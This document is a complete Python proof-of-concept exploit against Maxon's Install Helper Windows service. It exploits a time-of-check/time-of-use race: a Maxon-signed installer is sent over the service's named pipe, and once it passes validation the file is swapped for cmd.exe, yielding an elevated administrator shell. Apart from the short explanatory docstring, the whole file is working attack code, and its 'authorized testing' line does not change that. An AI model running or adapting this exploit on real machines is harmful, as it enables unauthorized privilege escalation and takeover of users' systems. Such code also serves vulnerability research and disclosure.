r"""
CinemaCoup - Maxon Install Helper LPE PoC
(OPERATION ZEROPOINT)

found a TOCTOU in Maxon's Install Helper service.

the service exposes an IPC named pipe that allows authenticated local users to communicate with it. installer validation happens before the job gets passed to an async worker, but the file isn't properly checked again before execution.

the worker later opens the supplied path and launches the file using the linked elevated token of the console user.

basically the validation and execution happen separately, leaving a race condition between the two.

Result: High IL administrator shell in the console session. this is NOT SYSTEM.

the installed service uses CreateProcessAsUserW with the console user's linked token instead of the SYSTEM execution path.

authorized local testing only.
"""

import ctypes
import ctypes.wintypes as wt
import json
import os
import re
import shutil
import struct
import subprocess
import sys
import tempfile
import threading
import time

sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
import pipe_send as ps

SERVICE = "Maxon Install Helper"
BAIT_CANDIDATES = [
    r"C:\Program Files\Maxon\Services\InstallHelper.exe",
    r"C:\Program Files\Maxon\App Manager\rga-uninstaller-helper.exe",
    r"C:\Program Files\Maxon\Tools\mx1.exe",
    r"C:\Program Files\Red Giant\Services\rguninstaller.exe",
]
CMD_EXE = os.path.join(os.environ.get("SystemRoot", r"C:\Windows"), "System32", "cmd.exe")

BURST = 24
TARGET_OK = 6
POLL_S = 8.0
ROUNDS = 3

def service_pid():
    try:
        out = subprocess.run(["sc.exe", "queryex", SERVICE], capture_output=True, text=True).stdout
        m = re.search(r"PID\s*:\s*(\d+)", out)
        return int(m.group(1)) if m else None
    except Exception:
        return None

def run_ps(cmd):
    return subprocess.run(["powershell", "-NoProfile", "-NonInteractive", "-Command", cmd],
                          capture_output=True, text=True)

def signer_ok(path):
    q = path.replace("'", "''")
    out = run_ps("$s = Get-AuthenticodeSignature -LiteralPath '%s'; "
             "if ($s.Status -eq 'Valid' -and $s.SignerCertificate) { "
             "$n = $s.SignerCertificate.GetNameInfo('SimpleName', $false); \"$($s.Status)|$n\" } "
             "else { \"$($s.Status)|\" }" % q).stdout.strip()
    status, _, name = out.partition("|")
    return status == "Valid" and name.strip().lower() == "maxon computer gmbh", out

def pick_bait():
    for p in BAIT_CANDIDATES:
        if not os.path.exists(p):
            continue
        ok, raw = signer_ok(p)
        print("  [bait] %s -> %s" % (p, raw))
        if ok:
            return p
    return None

def pipe_request(body, timeout=5000):
    raw = json.dumps(body).encode()
    h = ps.k32.CreateFileW(ps.PIPE, ps.GENERIC_READ | ps.GENERIC_WRITE, 0, None,
                           ps.OPEN_EXISTING, ps.FILE_FLAG_OVERLAPPED, None)
    if h in (None, ps.INVALID):
        return None, "open err=%d" % ctypes.get_last_error(), None
    try:
        msg = ps.frame(raw)
        d, e, n = ps.do_io(h, msg, 5000)
        if e:
            return None, "write " + e, None
        d, e, n = ps.do_io(h, None, timeout)
        if not d or len(d) < 16:
            return None, "reply " + (e or "empty"), None
        status = struct.unpack_from("<H", d, 6)[0]
        blen = struct.unpack_from("<Q", d, 8)[0]
        return status, None, d[16:16 + blen]
    finally:
        ps.k32.CloseHandle(h)

def force_swap(src, dst):
    last = None
    for i in range(400):
        try:
            os.replace(src, dst)
            return True, None
        except OSError as e:
            last = e

        try:
            if os.path.exists(dst):
                os.replace(dst, dst + ".old%d" % (i % 4))
                os.replace(src, dst)
                return True, None
        except OSError as e:
            last = e
        time.sleep(0.004)
    return False, last

class PROCENTRY(ctypes.Structure):
    _fields_ = [("dwSize", wt.DWORD), ("cntUsage", wt.DWORD), ("th32ProcessID", wt.DWORD),
                ("th32DefaultHeapID", ctypes.POINTER(ctypes.c_ulong)), ("th32ModuleID", wt.DWORD),
                ("cntThreads", wt.DWORD), ("th32ParentProcessID", wt.DWORD),
                ("pcPriClassBase", ctypes.c_long), ("dwFlags", wt.DWORD),
                ("szExeFile", wt.WCHAR * 260)]

tk = ctypes.WinDLL("kernel32", use_last_error=True)
tk.CreateToolhelp32Snapshot.restype = wt.HANDLE
tk.CreateToolhelp32Snapshot.argtypes = [wt.DWORD, wt.DWORD]
tk.Process32FirstW.argtypes = [wt.HANDLE, ctypes.POINTER(PROCENTRY)]
tk.Process32NextW.argtypes = [wt.HANDLE, ctypes.POINTER(PROCENTRY)]
tk.CloseHandle.argtypes = [wt.HANDLE]

def child_pids(parent_pid, exe="cmd.exe"):
    out = []
    snap = tk.CreateToolhelp32Snapshot(2, 0)
    if snap in (None, ps.INVALID):
        return out
    e = PROCENTRY()
    e.dwSize = ctypes.sizeof(PROCENTRY)
    ok = tk.Process32FirstW(snap, ctypes.byref(e))
    while ok:
        if e.th32ParentProcessID == parent_pid and e.szExeFile.lower() == exe.lower():
            out.append(e.th32ProcessID)
        ok = tk.Process32NextW(snap, ctypes.byref(e))
    tk.CloseHandle(snap)
    return out

def find_inner_cmds(marker):
    q = ("Get-Process cmd -ErrorAction SilentlyContinue | "
         "Where-Object { $_.MainWindowTitle -like '*%s*' } | "
         "Select-Object Id,SessionId,MainWindowTitle | ConvertTo-Json -Compress" % marker)
    out = (run_ps(q).stdout or "").strip()
    if not out:
        return []
    try:
        v = json.loads(out)
    except Exception:
        return []
    return v if isinstance(v, list) else [v]

def log_tail(n=14):
    p = r"C:\ProgramData\Maxon\Logs\InstallHelper.log"
    try:
        with open(p, "r", encoding="utf-8", errors="replace") as f:
            return "".join(f.readlines()[-n:])
    except Exception as e:
        return "(log read failed: %s)" % e

def main():
    print("=" * 78)
    print(" CinemaCoup - Maxon Install Helper TOCTOU -> elevated cmd PoC")
    print("=" * 78)

    pid = service_pid()
    if not pid:
        print("[!] service '%s' is not running" % SERVICE)
        return 2
    print("[*] service pid: %d" % pid)

    st, err, body = pipe_request({"resource": "/installhelper/checkpermissions",
                                  "actionType": 3, "content": {}})
    print("[*] checkpermissions: status=%s err=%s body=%r" % (st, err, body))
    if st != 0 or not body or b"true" not in body.lower():
        print("[!] no elevated console token available (checkpermissions != true); aborting")
        return 2

    work = os.path.join(tempfile.gettempdir(), "zp_lpe")
    os.makedirs(work, exist_ok=True)
    stage = os.path.join(work, "stage.exe")
    holder = os.path.join(work, "payload.bin")
    proof = os.path.join(work, "proof2.txt")
    inner_bat = os.path.join(work, "zp_inner.bat")
    lock = os.path.join(work, "win.lock")

    bait_src = pick_bait()
    if not bait_src:
        print("[!] no Valid Maxon-signed bait found")
        return 2
    shutil.copy2(CMD_EXE, holder)

    with open(inner_bat, "w", encoding="ascii", errors="replace", newline="\r\n") as f:
        f.write("@echo off\r\n")
        f.write('whoami /groups > "%s"\r\n' % proof)
        f.write("title CinemaCoup - Success\r\n")

    command = ('mkdir "%s" 2>nul && start "" cmd /K "%s" || exit'
               % (lock, inner_bat))

    args = ["/C", command]
    print("[*] payload cmd line: %s %s" % (stage, " ".join(args)))

    for rnd in range(1, ROUNDS + 1):
        print("\n--- round %d/%d ---" % (rnd, ROUNDS))
        shutil.rmtree(lock, ignore_errors=True)
        for p in (proof,):
            try:
                os.remove(p)
            except OSError:
                pass
        stage_tmp = os.path.join(work, "bait%d.exe" % rnd)
        shutil.copy2(bait_src, stage_tmp)
        ok, e = force_swap(stage_tmp, stage)
        if not ok:
            print("[!] could not stage bait: %s" % e)
            return 2
        print("[*] staged signed bait at %s" % stage)

        body = {"resource": "/installhelper/install", "actionType": 3,
                "content": {"path": stage, "arguments": args,
                            "productId": 424242, "taskId": int(time.time())}}
        results = []
        rlock = threading.Lock()
        barrier = threading.Barrier(BURST)

        def sender():
            barrier.wait()
            st, err, _ = pipe_request(body, timeout=5000)
            with rlock:
                results.append(st)

        ths = [threading.Thread(target=sender, daemon=True) for _ in range(BURST)]
        for t in ths:
            t.start()

        deadline = time.time() + 2.0
        while time.time() < deadline:
            with rlock:
                okc = sum(1 for s in results if s == 0)
            if okc >= TARGET_OK or len(results) >= BURST:
                break
            time.sleep(0.005)

        with rlock:
            okc = sum(1 for s in results if s == 0)
            badc = sum(1 for s in results if s == 403)
        print("[*] before swap: verified/enqueued=%d rejected403=%d replied=%d" % (okc, badc, len(results)))
        if okc == 0:
            print("[!] no request passed the signature gate; retrying")
            continue

        shutil.copy2(CMD_EXE, holder)
        ok, e = force_swap(holder, stage)
        print("[*] swapped validated file -> cmd.exe: %s %s" % (ok, "" if ok else e))
        if not ok:
            continue
        swap_at = time.time()

        inner = []
        t_end = time.time() + POLL_S
        while time.time() < t_end:
            if os.path.exists(proof) and os.path.getsize(proof) > 0:
                inner = find_inner_cmds("CinemaCoup - Success")
                if inner:
                    break
            time.sleep(0.03)

        for t in ths:
            t.join(timeout=0.1)
        with rlock:
            okc = sum(1 for s in results if s == 0)
            badc = sum(1 for s in results if s == 403)
        print("[*] after swap: verified/enqueued=%d rejected403=%d elapsed=%.2fs"
              % (okc, badc, time.time() - swap_at))

        if os.path.exists(proof) and os.path.getsize(proof) > 0:
            print("[+] elevated shell spawned. proof=%s" % proof)
            txt = open(proof, "r", encoding="mbcs", errors="replace").read()
            for line in txt.splitlines():
                if ("Mandatory Label" in line or "S-1-16-" in line
                        or ("Administrators" in line and "S-1-5-32-544" in line)):
                    print("    " + line.strip())
            if inner:
                for row in inner:
                    print("[+] elevated cmd: pid=%s session=%s title=%s"
                          % (row.get("Id"), row.get("SessionId"), row.get("MainWindowTitle")))
            else:
                print("[!] proof exists but no CinemaCoup - Success window seen yet "
                      "(the shell may take a moment to appear)")

            restore = os.path.join(work, "restore.exe")
            shutil.copy2(bait_src, restore)
            ok, e = force_swap(restore, stage)
            print("[*] restored signed bait at stage: %s" % ok)
            print("\n[*] log tail:\n" + log_tail())
            print("[*] A CinemaCoup - Success cmd window should be open on the desktop.")
            return 0
        else:
            print("[-] no elevated payload this round")
            print(log_tail(8))

    print("\n[-] PoC did not land after %d rounds" % ROUNDS)
    return 1

if __name__ == "__main__":
    sys.exit(main())
